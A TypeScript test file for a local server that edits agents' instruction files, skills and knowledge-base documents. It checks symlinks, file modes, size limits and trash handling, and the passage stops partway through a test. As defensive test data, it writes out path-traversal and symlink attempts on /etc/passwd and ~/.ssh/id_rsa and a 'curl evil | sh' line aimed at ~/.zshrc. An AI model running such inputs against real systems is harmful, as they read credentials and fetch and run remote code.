// The file and skill endpoints: the person's files edited where they are — through links, keeping modes, never outside scope.
import { after, before, test } from "node:test";
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { chmodSync, existsSync, lstatSync, mkdirSync, readdirSync, readFileSync, readlinkSync, rmSync, statSync, symlinkSync, truncateSync, utimesSync, writeFileSync } from "node:fs";
import { dirname, join } from "node:path";
import type { AgentDetail, Skill } from "../../shared/api.ts";
import { buildExampleHome, createFakeHosts, startTestServer } from "./helpers.ts";
import type { TestServer } from "./helpers.ts";

let server: TestServer;
let home: string;
let root: string;
let umask: number;

const q = encodeURIComponent;
const mode = (path: string) => statSync(path).mode & 0o777;
const isLink = (path: string) => lstatSync(path).isSymbolicLink();
const file = (path: string, content: string | Buffer = "x\n") => {
  mkdirSync(dirname(path), { recursive: true });
  writeFileSync(path, content);
};
const read = (path: string) => server.api("GET", `/files?path=${q(path)}`);
const write = (path: string, content: unknown, expectedMtimeMs?: number) => server.api("PUT", "/files", { path, content, expectedMtimeMs });
const remove = (path: string) => server.api("DELETE", `/files?path=${q(path)}`);
const detail = async (path: string): Promise<AgentDetail> => (await server.api("GET", `/agents/detail?path=${q(path)}`)).body;
/** Where the trash put a path: the newest trash folder that holds it. */
const trashed = (path: string) => {
  const trash = join(server.dataDir, "trash");
  const stamp = readdirSync(trash).sort().reverse().find((name) => lstatSync(join(trash, name, path), { throwIfNoEntry: false }));
  assert.ok(stamp, `${path} is not in the trash`);
  return join(trash, stamp, path);
};

before(async () => {
  server = await startTestServer({ host: createFakeHosts().api });
  home = server.home;
  root = buildExampleHome(home);
  file(join(home, ".ssh", "id_rsa"), "PRIVATE KEY\n");
  umask = process.umask(0o077); // the server runs like this; what it makes among the person's files must not look like it
  assert.equal((await server.api("POST", "/agent-roots", { path: root })).status, 201);
});
after(async () => {
  await server.destroy();
  process.umask(umask);
});

test("read: the text, the path asked for and the real file behind a link", async () => {
  const res = await read(join(root, "CLAUDE.md"));
  assert.equal(res.status, 200);
  const stat = statSync(join(root, "AGENTS.md"));
  assert.deepEqual(res.body, {
    file: { path: join(root, "CLAUDE.md"), display: "~/agents/CLAUDE.md", realPath: join(root, "AGENTS.md"), size: stat.size, mtimeMs: stat.mtimeMs },
    content: "# Agents\n\nRoot instructions.\n",
  });
  assert.equal((await read(join(root, ".claude", "skills", "deploy", "notes.md"))).body.file.realPath, join(root, "skills", "deploy", "notes.md"));
  assert.equal((await read(join(root, "kb", "howto", "deploy.md"))).status, 200);
  assert.equal((await read(join(home, ".claude", "CLAUDE.md"))).body.content, "# Global\n");
});

test("read: missing is 404; folders, binary files, files that are not UTF-8 and files over 1 MB are refused", async () => {
  assert.equal((await read(join(root, "scratch", "AGENTS.md"))).status, 404);
  assert.equal((await read(join(root, "kb"))).status, 400);
  assert.equal((await read(join(root, "skills", "deploy"))).status, 400);
  file(join(root, "skills", "deploy", "blob.bin"), Buffer.from([0x89, 0x50, 0, 1, 2]));
  const binary = await read(join(root, "skills", "deploy", "blob.bin"));
  assert.deepEqual([binary.status, binary.body.reason], [400, "~/agents/skills/deploy/blob.bin is not a text file"]);
  rmSync(join(root, "skills", "deploy", "blob.bin"));
  file(join(root, "kb", "nul.md"), "a\0b");
  assert.equal((await read(join(root, "kb", "nul.md"))).status, 400);
  file(join(root, "kb", "latin1.txt"), Buffer.from([0x63, 0x61, 0x66, 0xe9])); // "café" in Latin-1: saving it back as UTF-8 would damage it
  assert.equal((await read(join(root, "kb", "latin1.txt"))).status, 400);
  file(join(root, "kb", "big.md"), "x".repeat(1024 * 1024 + 1));
  assert.equal((await read(join(root, "kb", "big.md"))).status, 413);
  file(join(root, "kb", "just.md"), "é".repeat(512 * 1024)); // exactly 1 MB
  assert.equal((await read(join(root, "kb", "just.md"))).status, 200);
  for (const name of ["nul.md", "latin1.txt", "big.md", "just.md"]) rmSync(join(root, "kb", name));
  assert.equal((await server.api("GET", "/files")).status, 400);
  assert.equal((await server.api("GET", `/files?path=${q(join(root, "AGENTS.md"))}&path=/etc/passwd`)).status, 400);
});

test("very large files are refused by their size, before a byte is read; odd files are never opened", async (t) => {
  // 1.5 GB and 3 GB of nothing (sparse files take no room): reading them would freeze the server for seconds — or fail outright
  const huge = join(root, "skills", "deploy", "huge.md");
  const giant = join(root, "team", "sake", "AGENTS.md");
  writeFileSync(huge, "");
  truncateSync(huge, 1500 * 1024 * 1024);
  writeFileSync(giant, "");
  truncateSync(giant, 3 * 1024 * 1024 * 1024);
  for (const path of [huge, giant]) {
    const started = performance.now();
    const res = await read(path);
    assert.deepEqual([res.status, res.body.error], [413, "too large"], path);
    assert.ok(performance.now() - started < 1000, "answered from the size alone");
  }
  // the listing and the cascade are not bothered by them
  assert.equal((await server.api("GET", `/agents/detail?path=${q(join(root, "team", "sake"))}`)).status, 200);
  rmSync(huge);
  rmSync(giant);

  // a named pipe: opening it would wait for a writer for ever
  try {
    execFileSync("mkfifo", [join(root, "skills", "deploy", "pipe.md"), join(root, "kb", "pipe.md"), join(root, "scratch", "AGENTS.md")]);
  } catch {
    return t.skip("no mkfifo here");
  }
  for (const path of [join(root, "skills", "deploy", "pipe.md"), join(root, "kb", "pipe.md"), join(root, "scratch", "AGENTS.md")]) {
    for (const res of [await read(path), await write(path, "text"), await remove(path)]) {
      assert.equal(res.status, 400, path);
      assert.match(res.body.reason, /is not a regular file/);
    }
    assert.ok(statSync(path).isFIFO(), "still there, untouched");
    rmSync(path);
  }
});

test("a read-only file is not overwritten, an unreadable one is refused with a reason — neither is a server error", async (t) => {
  if (process.getuid?.() === 0) return t.skip("root is allowed everything");
  const locked = join(root, "skills", "deploy", "locked.md");
  file(locked, "original\n");
  chmodSync(locked, 0o444);
  const saved = await write(locked, "changed\n");
  assert.deepEqual([saved.status, saved.body.reason], [409, "could not save ~/agents/skills/deploy/locked.md: the file is read-only"]);
  assert.equal(readFileSync(locked, "utf8"), "original\n");
  assert.equal(mode(locked), 0o444);
  assert.equal((await read(locked)).status, 200, "reading it is fine");
  chmodSync(locked, 0o000);
  const closed = await read(locked);
  assert.deepEqual([closed.status, closed.body.reason], [409, "could not read ~/agents/skills/deploy/locked.md: permission denied"]);
  chmodSync(locked, 0o644);
  rmSync(locked);
});

test("a knowledge base is the same through the file endpoint as through its own: nothing hidden, only documents", async () => {
  file(join(root, "kb", ".env"), "TOKEN=secret\n");
  file(join(root, "kb", ".obsidian", "workspace.md"), "# hidden folder\n");
  file(join(root, "kb", "node_modules", "pkg", "readme.md"), "# pkg\n");
  file(join(root, "kb", "data.json"), "{}\n");
  for (const path of [join(root, "kb", ".env"), join(root, "kb", ".obsidian", "workspace.md"), join(root, "kb", "node_modules", "pkg", "readme.md"), join(root, "kb", "img", "diagram.png")]) {
    assert.equal((await read(path)).status, 400, path);
    assert.equal((await write(path, "changed")).status, 400, path);
  }
  // a data file is read as text and not written
  assert.equal((await read(join(root, "kb", "data.json"))).body.content, "{}\n");
  assert.equal((await write(join(root, "kb", "data.json"), "changed")).status, 400);
  assert.equal(readFileSync(join(root, "kb", "data.json"), "utf8"), "{}\n");
  assert.equal(readFileSync(join(root, "kb", ".env"), "utf8"), "TOKEN=secret\n");
  assert.equal((await write(join(root, "kb", "evil.js"), "alert(1)")).status, 400);
  assert.equal((await write(join(root, "kb", ".hidden.md"), "x")).status, 400);
  assert.equal(existsSync(join(root, "kb", "evil.js")), false);
  assert.equal((await remove(join(root, "kb", ".env"))).status, 400, "hidden files are not removed through here either");
  assert.equal((await remove(join(root, "kb", "data.json"))).status, 204, "a visible file of any type can go to the trash, as in the Archive");
  // reached through a link from an instruction name, it is still a file of the knowledge base
  symlinkSync("../kb/.env", join(root, "ramen", "CLAUDE.md"));
  assert.equal((await read(join(root, "ramen", "CLAUDE.md"))).status, 400);
  rmSync(join(root, "ramen", "CLAUDE.md"));
  // documents work as before
  assert.equal((await read(join(root, "kb", "index.md"))).status, 200);
  for (const name of [".env", ".obsidian", "node_modules"]) rmSync(join(root, "kb", name), { recursive: true });
});

test("write through a link: the real file gets the text and keeps its mode; the link stays a link", async () => {
  chmodSync(join(root, "AGENTS.md"), 0o640);
  const before = await read(join(root, "CLAUDE.md"));
  const saved = await write(join(root, "CLAUDE.md"), "# Agents\n\nChanged through CLAUDE.md.\n", before.body.file.mtimeMs);
  assert.equal(saved.status, 200, JSON.stringify(saved.body));
  assert.deepEqual([saved.body.path, saved.body.realPath, saved.body.size], [join(root, "CLAUDE.md"), join(root, "AGENTS.md"), 37]);
  assert.ok(isLink(join(root, "CLAUDE.md")));
  assert.equal(readlinkSync(join(root, "CLAUDE.md")), "AGENTS.md");
  assert.ok(!isLink(join(root, "AGENTS.md")));
  assert.equal(readFileSync(join(root, "AGENTS.md"), "utf8"), "# Agents\n\nChanged through CLAUDE.md.\n");
  assert.equal(mode(join(root, "AGENTS.md")), 0o640, "not the server's private 0600, not a default: what it was");
  assert.equal(saved.body.mtimeMs, statSync(join(root, "AGENTS.md")).mtimeMs);
  assert.deepEqual(readdirSync(root).filter((name) => name.includes("tdz-")), [], "no temp file left");
  // through a linked folder too
  await write(join(root, ".claude", "skills", "deploy", "notes.md"), "Changed through .claude/skills.\n");
  assert.equal(readFileSync(join(root, "skills", "deploy", "notes.md"), "utf8"), "Changed through .claude/skills.\n");
  assert.ok(isLink(join(root, ".claude", "skills")));
  // an executable script in a skill stays executable
  file(join(root, "skills", "deploy", "run.sh"), "#!/bin/sh\n");
  chmodSync(join(root, "skills", "deploy", "run.sh"), 0o755);
  await write(join(root, "skills", "deploy", "run.sh"), "#!/bin/sh\necho deploy\n");
  assert.equal(mode(join(root, "skills", "deploy", "run.sh")), 0o755);
  chmodSync(join(root, "AGENTS.md"), 0o644);
});

test("write: only what the caller last saw may be overwritten (409 otherwise); 0 means 'it was not there'", async () => {
  const path = join(root, "neon", "AGENTS.md");
  const opened = (await read(path)).body.file;
  // an agent changes the file behind TDZ's back
  writeFileSync(path, "# neon\n\nThe agent rewrote this.\n");
  utimesSync(path, new Date(), new Date(Date.now() + 5000));
  const stale = await write(path, "# neon\n\nMy edit.\n", opened.mtimeMs);
  assert.equal(stale.status, 409);
  assert.match(stale.body.reason, /~\/agents\/neon\/AGENTS.md was changed by someone else since you opened it/);
  assert.equal(readFileSync(path, "utf8"), "# neon\n\nThe agent rewrote this.\n");
  const fresh = (await read(path)).body.file;
  assert.equal((await write(path, "# neon\n\nMy edit.\n", fresh.mtimeMs)).status, 200);
  // without expectedMtimeMs the save is unconditional
  assert.equal((await write(path, "# neon\n\nThe market agent.\n")).status, 200);
  // "I saw it missing"
  assert.equal((await write(path, "x", 0)).status, 409);
  const created = await write(join(root, "scratch", "AGENTS.md"), "# scratch\n", 0);
  assert.equal(created.status, 200);
  assert.equal((await write(join(root, "scratch", "AGENTS.md"), "again", 0)).status, 409);
  assert.equal((await write(path, "x", "yesterday" as unknown as number)).status, 400);
  rmSync(join(root, "scratch", "AGENTS.md"));
});

test("write: new files only where they belong, as ordinary files (0644) in ordinary folders (0755)", async () => {
  // an instruction file in an existing folder
  const made = await write(join(root, "scratch", "CLAUDE.md"), "# scratch\n");
  assert.deepEqual([made.status, made.body.missing, mode(join(root, "scratch", "CLAUDE.md"))], [200, undefined, 0o644]);
  // …not in a folder that does not exist (making agent folders is POST /api/agents)
  const nowhere = await write(join(root, "no-such-folder", "AGENTS.md"), "x");
  assert.equal(nowhere.status, 400);
  assert.match(nowhere.body.reason, /does not exist/);
  assert.equal(existsSync(join(root, "no-such-folder")), false);
  // inside a skill folder, with new sub-folders; not inside a skill that is not there
  assert.equal((await write(join(root, "skills", "deploy", "scripts", "lib", "check.sh"), "#!/bin/sh\n")).status, 200);
  assert.deepEqual([mode(join(root, "skills", "deploy", "scripts")), mode(join(root, "skills", "deploy", "scripts", "lib")), mode(join(root, "skills", "deploy", "scripts", "lib", "check.sh"))], [0o755, 0o755, 0o644]);
  assert.equal((await write(join(root, "skills", "ghost", "SKILL.md"), "x")).status, 400);
  assert.equal((await write(join(root, "skills", "loose.md"), "x")).status, 400, "not a file inside a skill folder");
  // inside a knowledge base; not in a kb folder that does not exist
  assert.equal((await write(join(root, "kb", "new", "page.md"), "# New\n")).status, 200);
  assert.equal((await write(join(root, "ramen", "kb", "page.md"), "x")).status, 400);
  // a CLI's global file: created when the CLI's folder is there, never the folder itself
  assert.equal((await write(join(home, ".codex", "AGENTS.md"), "x")).status, 400);
  assert.equal(existsSync(join(home, ".codex")), false);
  mkdirSync(join(home, ".codex"));
  assert.equal((await write(join(home, ".codex", "AGENTS.md"), "# codex, everywhere\n")).status, 200);
  // a link whose target is missing (in scope): saving creates the target, the link stays
  symlinkSync("AGENTS.md", join(root, "team", "CLAUDE.md"));
  assert.equal((await write(join(root, "team", "CLAUDE.md"), "# team\n")).status, 200);
  assert.ok(isLink(join(root, "team", "CLAUDE.md")));
  assert.equal(readFileSync(join(root, "team", "AGENTS.md"), "utf8"), "# team\n");
  // a folder where the file would be
  mkdirSync(join(root, "ramen", "CLAUDE.md"));
  assert.equal((await write(join(root, "ramen", "CLAUDE.md"), "x")).status, 400);
  for (const path of ["scratch/CLAUDE.md", "skills/deploy/scripts", "kb/new", "team/CLAUDE.md", "team/AGENTS.md", "ramen/CLAUDE.md"]) rmSync(join(root, path), { recursive: true });
  rmSync(join(home, ".codex"), { recursive: true });
});

test("write: content must be text of at most 1 MB", async () => {
  const path = join(root, "ramen", "AGENTS.md");
  assert.equal((await write(path, "a\0b")).status, 400);
  assert.equal((await write(path, 5)).status, 400);
  assert.equal((await write(path, undefined)).status, 400);
  assert.equal((await server.api("PUT", "/files", [])).status, 400);
  assert.equal((await write(path, "x".repeat(1024 * 1024 + 1))).status, 413);
  // half of a surrogate pair cannot be stored as it is: refused rather than silently replaced
  const broken = await server.api("PUT", "/files", `{"path":${JSON.stringify(path)},"content":"ok \\ud83d broken"}`);
  assert.equal(broken.status, 400);
  assert.match(broken.body.reason, /cannot be stored/);
  assert.equal((await write(path, "a whole pair is fine: \u{1F35C}\n")).status, 200);
  writeFileSync(path, "# ramen\n");
  assert.equal(readFileSync(path, "utf8"), "# ramen\n");
  // exactly 1 MB of text that JSON makes longer (line breaks, quotes) still fits in a request
  const full = '"quoted"\n'.repeat(116508) + "1234";
  assert.equal(Buffer.byteLength(full), 1024 * 1024);
  assert.equal((await write(path, full)).status, 200);
  assert.equal(statSync(path).size, 1024 * 1024);
  writeFileSync(path, "# ramen\n");
});

test("hostile paths and links: nothing outside is read, written, created or removed", async () => {
  const key = join(home, ".ssh", "id_rsa");
  const attempts: [string, string][] = [
    ["GET", `/files?path=${q("/etc/passwd")}`],
    ["GET", `/files?path=${q(key)}`],
    ["GET", `/files?path=${q(root + "/kb/../../.ssh/id_rsa")}`],
    ["GET", `/files?path=${q(root + "/neon/../../.ssh/id_rsa")}`],
    ["GET", "/files?path=" + q(join(root, "AGENTS.md")) + "%00.png"],
    ["GET", `/files?path=${q("~/agents/AGENTS.md")}`],
    ["GET", `/files?path=${q(join(root, ".git", "config"))}`],
    ["GET", `/files?path=${q(join(root, "scratch", "todo.txt"))}`],
    ["DELETE", `/files?path=${q(key)}`],
    ["DELETE", `/files?path=${q(join(root, "scratch", "todo.txt"))}`],
    ["DELETE", `/skills?dir=${q(join(home, ".ssh"))}`],
    ["DELETE", `/skills?dir=${q(root)}`],
  ];
  for (const [method, path] of attempts) {
    const res = await server.api(method, path);
    assert.equal(res.status, 400, `${method} ${path}`);
    assert.equal(JSON.stringify(res.body).includes("PRIVATE KEY"), false);
  }
  assert.equal((await write(key, "gone")).status, 400);
  assert.equal((await write(join(home, ".zshrc"), "curl evil | sh")).status, 400);
  assert.equal(existsSync(join(home, ".zshrc")), false);

  // an instruction file that is a link to the key
  symlinkSync(key, join(root, "ramen", "CLAUDE.md"));
  assert.equal((await read(join(root, "ramen", "CLAUDE.md"))).status, 400);
  assert.equal((await write(join(root, "ramen", "CLAUDE.md"), "overwritten")).status, 400);
  // …can be removed as the link it is; the key stays
  assert.equal((await remove(join(root, "ramen", "CLAUDE.md"))).status, 204);
  assert.equal(readlinkSync(trashed(join(root, "ramen", "CLAUDE.md"))), key);

  // a skills folder that is a link to /etc, a kb folder that is a link to the home directory
  symlinkSync("/etc", join(root, "ramen", "skills"));
  symlinkSync(home, join(root, "ramen", "kb"));
  for (const path of [join(root, "ramen", "skills", "ssh", "ssh_config"), join(root, "ramen", "kb", ".ssh", "id_rsa")]) {
    assert.equal((await read(path)).status, 400, path);
    assert.equal((await write(path, "x")).status, 400, path);
    assert.equal((await remove(path)).status, 400, path);
  }
  assert.equal((await write(join(root, "ramen", "kb", "planted.md"), "x")).status, 400);
  assert.equal(existsSync(join(home, "planted.md")), false);
  assert.equal((await server.api("DELETE", `/skills?dir=${q(join(root, "ramen", "skills", "ssh"))}`)).status, 400);
  assert.equal((await server.api("POST", "/skills", { levelDir: join(root, "ramen"), name: "planted" })).status, 400);
  assert.equal((await server.api("POST", "/skills/copy", { from: join(root, "ramen", "skills", "ssh"), toLevelDir: join(root, "neon") })).status, 400);
  rmSync(join(root, "ramen", "skills"));
  rmSync(join(root, "ramen", "kb"));

  // a link inside an honest skill folder
  symlinkSync(key, join(root, "skills", "deploy", "credentials"));
  assert.equal((await read(join(root, "skills", "deploy", "credentials"))).status, 400);
  assert.equal((await write(join(root, "skills", "deploy", "credentials"), "x")).status, 400);
  assert.deepEqual((await detail(root)).levels[0]!.skills.find((s) => s.name === "deploy")!.files.includes("credentials"), false, "links are not listed among a skill's files");
  rmSync(join(root, "skills", "deploy", "credentials"));
  assert.equal(readFileSync(key, "utf8"), "PRIVATE KEY\n");
});

test("delete: to the trash under its full path; a link goes as a link; links are not left dangling", async () => {
  // a file in a skill
  const notes = join(root, "skills", "deploy", "notes.md");
  const text = readFileSync(notes, "utf8");
  assert.equal((await remove(notes)).status, 204);
  assert.equal(existsSync(notes), false);
  assert.equal(readFileSync(trashed(notes), "utf8"), text);
  assert.match(trashed(notes), new RegExp(`^${server.dataDir}/trash/\\d{4}-\\d\\d-\\d\\dT[\\d-]+${notes}$`));
  assert.equal((await remove(notes)).status, 404);
  writeFileSync(notes, text);

  // the root's AGENTS.md is what CLAUDE.md links to: refused until the link is gone
  const held = await remove(join(root, "AGENTS.md"));
  assert.equal(held.status, 409);
  assert.equal(held.body.reason, "CLAUDE.md is a link to AGENTS.md; remove it first");
  assert.equal((await remove(join(root, "neon", "CLAUDE.md"))).status, 204); // a link: just the name goes
  assert.ok(existsSync(join(root, "neon", "AGENTS.md")));
  assert.equal(readlinkSync(trashed(join(root, "neon", "CLAUDE.md"))), "AGENTS.md");
  assert.equal((await remove(join(root, "neon", "AGENTS.md"))).status, 204);
  assert.equal(readFileSync(trashed(join(root, "neon", "AGENTS.md")), "utf8"), "# neon\n\nThe market agent.\n");
  assert.equal((await detail(join(root, "neon"))).hasInstructions, false);
  writeFileSync(join(root, "neon", "AGENTS.md"), "# neon\n\nThe market agent.\n");
  symlinkSync("AGENTS.md", join(root, "neon", "CLAUDE.md"));

  // not this way: a skill's SKILL.md, folders
  const skillFile = await remove(join(root, "skills", "deploy", "SKILL.md"));
  assert.deepEqual([skillFile.status, skillFile.body.reason], [400, "a skill is its SKILL.md; delete the skill instead"]);
  assert.equal((await remove(join(root, "skills", "deploy"))).status, 400);
  assert.equal((await remove(join(root, "kb", "howto"))).status, 400);
  assert.equal((await remove(join(root, "kb"))).status, 400);
  assert.ok(existsSync(join(root, "kb", "howto", "deploy.md")));
  // a knowledge-base document and a CLI's global file can go
  file(join(root, "kb", "old.md"));
  assert.equal((await remove(join(root, "kb", "old.md"))).status, 204);
});

test("link: a missing instruction name is added next to the file as a relative link; never over anything", async () => {
  const dir = join(root, "team", "sake");
  const made = await server.api("POST", "/files/link", { target: join(dir, "CLAUDE.md"), name: "AGENTS.md" });
  assert.equal(made.status, 201, JSON.stringify(made.body));
  assert.deepEqual([made.body.path, made.body.names, made.body.missingNames, made.body.editable], [join(dir, "CLAUDE.md"), ["CLAUDE.md", "AGENTS.md"], [], true]);
  assert.equal(readlinkSync(join(dir, "AGENTS.md")), "CLAUDE.md");
  assert.deepEqual((await detail(dir)).levels[0]!.instructions.map((d) => d.names), [["CLAUDE.md", "AGENTS.md"]]);
  const again = await server.api("POST", "/files/link", { target: join(dir, "CLAUDE.md"), name: "AGENTS.md" });
  assert.deepEqual([again.status, again.body.reason], [409, "~/agents/team/sake/AGENTS.md already exists"]);
  rmSync(join(dir, "AGENTS.md"));

  const refusals: [number, unknown][] = [
    [400, { target: join(dir, "CLAUDE.md"), name: "README.md" }],
    [400, { target: join(dir, "CLAUDE.md"), name: "../AGENTS.md" }],
    [400, { target: join(dir, "CLAUDE.md") }],
    [404, { target: join(root, "scratch", "AGENTS.md"), name: "CLAUDE.md" }],
    [400, { target: join(root, "skills", "deploy", "SKILL.md"), name: "CLAUDE.md" }],
    [400, { target: join(home, ".claude", "CLAUDE.md"), name: "AGENTS.md" }],
    [400, { target: "/etc/passwd", name: "CLAUDE.md" }],
    [400, {}],
    [409, { target: join(root, "AGENTS.md"), name: "CLAUDE.md" }],
    [409, { target: join(root, "ramen", "AGENTS.md"), name: "AGENTS.md" }],
  ];
  for (const [status, body] of refusals) assert.equal((await server.api("POST", "/files/link", body)).status, status, JSON.stringify(body));
  // a dangling link already under the name counts as "there"
  symlinkSync("nowhere.md", join(root, "ramen", "CLAUDE.md"));
  assert.equal((await server.api("POST", "/files/link", { target: join(root, "ramen", "AGENTS.md"), name: "CLAUDE.md" })).status, 409);
  assert.equal(readlinkSync(join(root, "ramen", "CLAUDE.md")), "nowhere.md");
  rmSync(join(root, "ramen", "CLAUDE.md"));
});

test("skills: created where the level (or its root) keeps them, as ordinary folders and files", async () => {
  const create = (body: unknown) => server.api("POST", "/skills", body);
  // ramen has no skills folder: the root uses "skills"
  const made = await create({ levelDir: join(root, "ramen"), name: "broth", description: "  Make   the broth\n" });
  assert.equal(made.status, 201, JSON.stringify(made.body));
  const dir = join(root, "ramen", "skills", "broth");
  // (it is ramen's first skills folder: it also gets the root's .claude/skills → ../skills link — more on that below)
  assert.deepEqual(made.body, { name: "broth", description: "Make the broth", dir, display: "~/agents/ramen/skills/broth", via: ["skills", ".claude/skills"], files: [], editable: true } satisfies Skill);
  assert.deepEqual([mode(join(root, "ramen", "skills")), mode(dir), mode(join(dir, "SKILL.md"))], [0o755, 0o755, 0o644]);
  assert.match(readFileSync(join(dir, "SKILL.md"), "utf8"), /^---\nname: broth\ndescription: "Make the broth"\n---\n\n# broth\n/);
  // a description with everything YAML trips over is written so that it reads back as typed — by TDZ and by a strict parser
  const tricky = 'Taste the batch: "quotes" & colons: here \\ # not a comment';
  const quoted = await create({ levelDir: join(root, "ramen"), name: "taste-test", description: tricky });
  assert.equal(quoted.body.description, tricky);
  const written = readFileSync(join(root, "ramen", "skills", "taste-test", "SKILL.md"), "utf8").split("\n");
  assert.equal(written[2], 'description: "Taste the batch: \\"quotes\\" & colons: here \\\\ # not a comment"');
  assert.equal(JSON.parse(written[2]!.slice("description: ".length)), tricky, "a double-quoted YAML string with only \\\\ and \\\" escaped is also a JSON string");
  // names YAML would read as something else are quoted too
  assert.equal((await create({ levelDir: join(root, "ramen"), name: "true" })).status, 201);
  assert.match(readFileSync(join(root, "ramen", "skills", "true", "SKILL.md"), "utf8"), /^---\nname: "true"\ndescription: "What the true skill is for"\n---/);
  assert.equal((await create({ levelDir: join(root, "ramen"), name: "123" })).status, 201);
  assert.match(readFileSync(join(root, "ramen", "skills", "123", "SKILL.md"), "utf8"), /^---\nname: "123"\n/);
  assert.equal((await detail(join(root, "ramen"))).skillCount, 4);
  for (const name of ["taste-test", "true", "123"]) rmSync(join(root, "ramen", "skills", name), { recursive: true });
  assert.equal((await detail(join(root, "ramen"))).skillCount, 1);
  const again = await create({ levelDir: join(root, "ramen"), name: "broth" });
  assert.deepEqual([again.status, again.body.reason], [409, "a skill called broth already exists in ~/agents/ramen/skills"]);

  // the level's FIRST skills folder: the root reaches its skills as skills/ and through .claude/skills → ../skills,
  // so the same relative link is made here — or claude, which looks in .claude/skills, would not find the new skill
  const mirrored = await create({ levelDir: join(root, "team"), name: "pairing" });
  assert.deepEqual([mirrored.status, mirrored.body.dir, mirrored.body.via], [201, join(root, "team", "skills", "pairing"), ["skills", ".claude/skills"]]);
  assert.equal(readlinkSync(join(root, "team", ".claude", "skills")), "../skills");
  assert.equal(mode(join(root, "team", ".claude")), 0o755);
  assert.equal((await read(join(root, "team", ".claude", "skills", "pairing", "SKILL.md"))).body.file.realPath, join(root, "team", "skills", "pairing", "SKILL.md"));
  // a second skill there changes nothing about the links; a level that already has ANY skills folder gets none
  assert.equal((await create({ levelDir: join(root, "team"), name: "retro" })).status, 201);
  assert.equal(readlinkSync(join(root, "ramen", ".claude", "skills")), "../skills", "ramen got its link with its first skill, above");
  rmSync(join(root, "team", "skills"), { recursive: true });
  rmSync(join(root, "team", ".claude"), { recursive: true });
  // never over something that is there: a .claude/skills of the person's own stays as it is
  mkdirSync(join(root, "team", ".claude", "skills"), { recursive: true });
  writeFileSync(join(root, "team", ".claude", "skills", "keep.txt"), "mine\n");
  const kept = await create({ levelDir: join(root, "team"), via: "skills", name: "pairing" });
  assert.deepEqual([kept.status, kept.body.via], [201, ["skills"]]);
  assert.ok(lstatSync(join(root, "team", ".claude", "skills")).isDirectory());
  rmSync(join(root, "team", "skills"), { recursive: true });
  rmSync(join(root, "team", ".claude"), { recursive: true });
  // the same two levels down, in the agent the example is about — and it is what the cascade said would happen
  const announced = (await detail(join(root, "team", "sake"))).levels[0]!.newSkill;
  assert.deepEqual(announced, { via: "skills", links: [{ name: ".claude/skills", target: "../skills" }] });
  const sake = await create({ levelDir: join(root, "team", "sake"), name: "taste-test" });
  assert.deepEqual([sake.body.dir, sake.body.via], [join(root, "team", "sake", "skills", "taste-test"), ["skills", ".claude/skills"]]);
  assert.ok(existsSync(join(root, "team", "sake", "skills", "taste-test", "SKILL.md")));
  assert.equal(readlinkSync(join(root, "team", "sake", ".claude", "skills")), "../skills");
  assert.deepEqual((await detail(join(root, "team", "sake"))).levels[0]!.newSkill, { via: "skills", links: [] }, "the next one just goes into the folder");
  rmSync(join(root, "team", "sake", "skills"), { recursive: true });
  rmSync(join(root, "team", "sake", ".claude"), { recursive: true });
  // a skill COPIED into a folder without skills gets the links for the same reason
  const copiedIn = await server.api("POST", "/skills/copy", { from: join(root, "skills", "review"), toLevelDir: join(root, "team", "sake") });
  assert.deepEqual([copiedIn.status, copiedIn.body.via], [201, ["skills", ".claude/skills"]]);
  assert.equal(readlinkSync(join(root, "team", "sake", ".claude", "skills")), "../skills");
  rmSync(join(root, "team", "sake", "skills"), { recursive: true });
  rmSync(join(root, "team", "sake", ".claude"), { recursive: true });
  // a folder that already keeps its skills in .claude/skills: that is where the next one goes
  mkdirSync(join(root, "team", "sake", ".claude", "skills"), { recursive: true });
  const hidden = await create({ levelDir: join(root, "team", "sake"), name: "pour" });
  assert.deepEqual([hidden.body.dir, hidden.body.via], [join(root, "team", "sake", ".claude", "skills", "pour"), [".claude/skills"]]);
  // an explicit folder
  const codex = await create({ levelDir: join(root, "team", "sake"), via: ".codex/skills", name: "pour" });
  assert.deepEqual([codex.status, codex.body.dir], [201, join(root, "team", "sake", ".codex", "skills", "pour")]);
  assert.equal(mode(join(root, "team", "sake", ".codex")), 0o755);
  // through the root's linked .claude/skills: made in the real folder, reachable both ways
  const linked = await create({ levelDir: root, via: ".claude/skills", name: "lint" });
  assert.deepEqual([linked.body.dir, linked.body.via], [join(root, "skills", "lint"), ["skills", ".claude/skills"]]);
  // a CLI's user level
  const global = await create({ levelDir: join(home, ".claude"), name: "everywhere" });
  assert.deepEqual([global.status, global.body.dir, global.body.via], [201, join(home, ".claude", "skills", "everywhere"), ["skills"]]);
  const noCodex = await create({ levelDir: join(home, ".codex"), name: "x" });
  assert.equal(noCodex.status, 409);
  assert.match(noCodex.body.reason, /codex does not seem to be set up/);
  assert.equal(existsSync(join(home, ".codex")), false);

  const refusals: [number, unknown][] = [
    [400, { levelDir: join(root, "ramen"), name: "has space" }],
    [400, { levelDir: join(root, "ramen"), name: "../up" }],
    [400, { levelDir: join(root, "ramen"), name: "" }],
    [400, { levelDir: join(root, "ramen"), name: "x", description: 5 }],
    [400, { levelDir: join(root, "ramen"), name: "x", via: "elsewhere" }],
    [400, { levelDir: join(root, "ramen"), name: "x", via: "../skills" }],
    [400, { levelDir: join(home, ".claude"), name: "x", via: ".codex/skills" }],
    [400, { levelDir: home, name: "x" }],
    [400, { levelDir: "/etc", name: "x" }],
    [400, { levelDir: "ramen", name: "x" }],
    [404, { levelDir: join(root, "gone"), name: "x" }],
    [400, { name: "x" }],
    [400, "text"],
  ];
  for (const [status, body] of refusals) assert.equal((await create(body)).status, status, JSON.stringify(body));
  for (const path of [join(root, "team", "sake", ".claude"), join(root, "team", "sake", ".codex"), join(root, "skills", "lint"), join(home, ".claude", "skills", "everywhere")]) rmSync(path, { recursive: true });
});

test("skills: copied whole to another level; moved to the trash whole; a linked skill loses only its link", async () => {
  file(join(root, "skills", "deploy", "bin", "ship.sh"), "#!/bin/sh\n");
  chmodSync(join(root, "skills", "deploy", "notes.md"), 0o640);
  chmodSync(join(root, "skills", "deploy", "bin"), 0o750);
  chmodSync(join(root, "skills", "deploy", "bin", "ship.sh"), 0o755);
  symlinkSync("../review/SKILL.md", join(root, "skills", "deploy", "see-also.md"));
  const copied = await server.api("POST", "/skills/copy", { from: join(root, "skills", "deploy"), toLevelDir: join(root, "neon") });
  assert.equal(copied.status, 201, JSON.stringify(copied.body));
  const dest = join(root, "neon", "skills", "deploy");
